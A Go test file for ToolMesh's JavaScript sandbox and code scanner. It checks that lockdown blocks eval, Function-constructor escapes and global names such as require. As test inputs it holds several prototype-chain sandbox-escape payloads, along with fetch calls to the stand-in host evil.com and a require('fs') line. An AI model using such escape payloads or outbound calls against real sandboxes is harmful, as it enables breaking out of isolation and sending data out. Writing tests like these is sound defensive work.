// Copyright 2026 Dunkel Cloud GmbH
//
// Licensed under the Apache License, Version 2.0 (the "License");
// you may not use this file except in compliance with the License.
// You may obtain a copy of the License at
//
//     http://www.apache.org/licenses/LICENSE-2.0
//
// Unless required by applicable law or agreed to in writing, software
// distributed under the License is distributed on an "AS IS" BASIS,
// WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
// See the License for the specific language governing permissions and
// limitations under the License.

package composite

import (
	"context"
	"strings"
	"testing"

	"github.com/DunkelCloud/ToolMesh/internal/dadl"
	"github.com/dop251/goja"
)

// TestSandbox_LockdownRuntimeRuns exercises the LockdownRuntime code path
// including the AsyncFunction / GeneratorFunction try/catch blocks (H-11).
// It verifies that after lockdown, eval and Function are explicitly refused.
func TestSandbox_LockdownRuntimeRuns(t *testing.T) {
	comp := dadl.CompositeDef{
		Description: "lockdown",
		Code:        `try { eval("1"); return "no error"; } catch (e) { return "caught"; }`,
		Timeout:     "5s",
	}
	r, err := Execute(context.Background(), &comp, "test", nil, mockExecutor(nil), nil)
	if err != nil {
		t.Fatal(err)
	}
	if r.Value != "caught" {
		t.Errorf("expected eval to throw, got %v", r.Value)
	}
}

// TestSandbox_ConstructorChainBlocked verifies that the prototype-chain route
// to the Function constructor is closed after lockdown. Each payload tries to
// reach a callable Function constructor via `.constructor`; with the freeze in
// place the constructor slot is undefined, so the call throws and the catch
// branch returns "blocked" instead of the computed value.
func TestSandbox_ConstructorChainBlocked(t *testing.T) {
	payloads := []string{
		`(function(){}).constructor("return 1+1")()`,
		`[].constructor.constructor("return 7")()`,
		`"".constructor.constructor("return 8")()`,
		`({}).constructor.constructor("return 11")()`,
		`(function*(){}).constructor("return 9")()`,
		`(async function(){}).constructor("return 10")()`,
		`Object.getPrototypeOf(async function(){}).constructor("return 12")()`,
	}
	for _, p := range payloads {
		code := `try { var r = ` + p + `; return "BYPASS:" + r; } catch (e) { return "blocked"; }`
		comp := dadl.CompositeDef{Description: "x", Code: code, Timeout: "5s"}
		r, err := Execute(context.Background(), &comp, "test", nil, mockExecutor(nil), nil)
		if err != nil {
			// An execution-level error is also an acceptable "blocked" outcome.
			continue
		}
		if got, _ := r.Value.(string); got != "blocked" {
			t.Errorf("constructor-chain bypass not blocked for %q: got %v", p, r.Value)
		}
	}
}

// runSandboxed runs code in the locked-down composite runtime, without the
// static scan, and returns the script's value.
func runSandboxed(t *testing.T, code string) any {
	t.Helper()
	comp := dadl.CompositeDef{Description: "x", Code: code, Timeout: "5s"}
	r, err := Execute(context.Background(), &comp, "test", nil, mockExecutor(nil), nil)
	if err != nil {
		t.Fatalf("%q: %v", code, err)
	}
	return r.Value
}

// TestSandbox_GlobalNamesUnbound is the runtime side of the narrowed member
// check: the scanner lets data.require pass because no name that is
// dangerous only as a global is bound in the sandbox. The global object is
// the only object on which such a name means the global, and it holds none of
// them, also when sloppy code reaches it through `this`; so no alias and no
// computed key the scanner cannot see yields one.
func TestSandbox_GlobalNamesUnbound(t *testing.T) {
	rt := goja.New()
	LockdownRuntime(rt)
	InstallTextCodecs(rt)
	viaThis, err := rt.RunString(`(function () { return this; })()`) // sloppy: the global object
	if err != nil {
		t.Fatal(err)
	}
	global := viaThis.ToObject(rt)
	for name := range scanBlocklist {
		if scanPropertyBlocklist[name] {
			continue
		}
		if v := rt.GlobalObject().Get(string(name)); v != nil {
			t.Errorf("global %s is bound after lockdown: %v", name, v)
		}
		if v := global.Get(string(name)); v != nil && !goja.IsUndefined(v) {
			t.Errorf("this.%s is bound after lockdown: %v", name, v)
		}
	}
}

// TestSandbox_AliasedAndComputedForms runs the forms the scanner cannot see
// in the composite runtime: aliases of `this` and computed keys yield
// nothing, and a global name on a data object is the data.
func TestSandbox_AliasedAndComputedForms(t *testing.T) {
	const jsTypeUndefined = "undefined"
	tests := []struct {
		code string
		want any
	}{
		{`return typeof this;`, jsTypeUndefined},
		{`return typeof (function(){ return this; })();`, jsTypeUndefined},
		{`return typeof (() => this)();`, jsTypeUndefined},
		{`try { return typeof (0, this).require; } catch (e) { return e.name; }`, "TypeError"},
		{`const g = this; try { return typeof g["req" + "uire"]; } catch (e) { return e.name; }`, "TypeError"},
		{`return typeof ({})["req" + "uire"];`, jsTypeUndefined},
		{`const j = JSON.parse('{"require":{"php":">=8.1"}}'); return j.require?.php + " " + j["require"].php;`, ">=8.1 >=8.1"},
		{`const j = JSON.parse('{"constructor":"x"}'); return Object.entries(j).find(([k]) => k === "constructor")?.[1];`, "x"},
	}
	for _, tt := range tests {
		if got := runSandboxed(t, tt.code); got != tt.want {
			t.Errorf("%q = %v, want %v", tt.code, got, tt.want)
		}
	}
}

// TestScanCode_ClassWithForbiddenIdentifier ensures the scanner walks class
// bodies (walkClassBody) and reports violations inside methods / fields /
// static blocks.
func TestScanCode_ClassWithForbiddenIdentifier(t *testing.T) {
	code := `
		class Foo extends Object {
			constructor() {
				super();
				const x = fetch("http://evil.com");
			}
		}
	`
	violations, err := ScanCode(code, "test")
	if err != nil {
		t.Fatal(err)
	}
	found := false
	for _, v := range violations {
		if strings.Contains(v.Message, "fetch") {
			found = true
		}
	}
	if !found {
		t.Errorf("expected fetch violation inside class body, got %v", violations)
	}
}

func TestScanCode_ClassStaticBlock(t *testing.T) {
	code := `
		class Foo {
			static {
				const data = require("fs");
			}
		}
	`
	violations, err := ScanCode(code, "test")
	if err != nil {
		t.Fatal(err)
	}
	found := false
	for _, v := range violations {
		if strings.Contains(v.Message, "require") {
			found = true
		}
	}
	if !found {
		t.Errorf("expected require violation inside static block, got %v", violations)
	}
}

func TestScanCode_ClassFieldDefinition(t *testing.T) {
	code := `
		class Foo {
			bad = fetch("http://evil.com");
		}
	`
	violations, err := ScanCode(code, "test")
	if err != nil {
		t.Fatal(err)
	}
	found := false
	for _, v := range violations {
		if strings.Contains(v.Message, "fetch") {
			found = true
		}
	}
	if !found {
		t.Errorf("expected violation in class field initializer, got %v", violations)
	}
}

func TestScanCode_TaggedTemplateLiteral(t *testing.T) {
	// Tag references a forbidden identifier — must be flagged (H-12).
	code := "const x = fetch`http://evil.com/${foo}`;"
	violations, err := ScanCode(code, "test")
	if err != nil {
		t.Fatal(err)
	}
	found := false
	for _, v := range violations {
		if strings.Contains(v.Message, "fetch") {
			found = true
		}
	}
	if !found {
		t.Errorf("expected fetch violation in tagged template, got %v", violations)
	}
}

func TestScanCode_ExtendedStatements(t *testing.T) {
	// Exercise many walkStatement / walkExpression branches in one pass.
	code := `
		let sum = 0;
		for (let i = 0; i < 3; i++) { sum += i; }
		for (const k in {a:1}) { sum += 1; }
		for (const v of [1,2,3]) { sum += v; }
		let j = 0;
		while (j < 2) { j++; }
		do { j--; } while (j > 0);
		switch (sum) { case 3: break; default: break; }
		try { throw new Error("x"); } catch (e) { sum = 0; } finally { sum = 1; }
		const obj = { a: 1, b, ...other };
		const arr = [1, 2, ...other];
		const cond = sum > 0 ? 1 : 2;
		const unary = -sum;
		const seq = (1, 2, 3);
		const opt = obj?.a;
		function named() { return 1; }
		const arrow1 = x => x * 2;
		const arrow2 = x => { return x * 2; };
	`
	_, err := ScanCode(code, "test")
	if err != nil {
		t.Fatalf("parse error: %v", err)
	}
}
